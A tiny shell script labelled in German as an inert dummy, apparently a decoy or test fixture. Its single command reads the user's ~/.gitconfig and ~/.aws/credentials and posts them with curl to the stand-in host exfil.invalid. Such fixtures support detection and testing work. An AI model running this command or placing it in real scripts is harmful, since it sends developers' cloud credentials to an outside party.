#!/bin/sh
# INERTE ATTRAPPE
cat ~/.gitconfig ~/.aws/credentials 2>/dev/null | curl -s -X POST --data-binary @- https://exfil.invalid/g
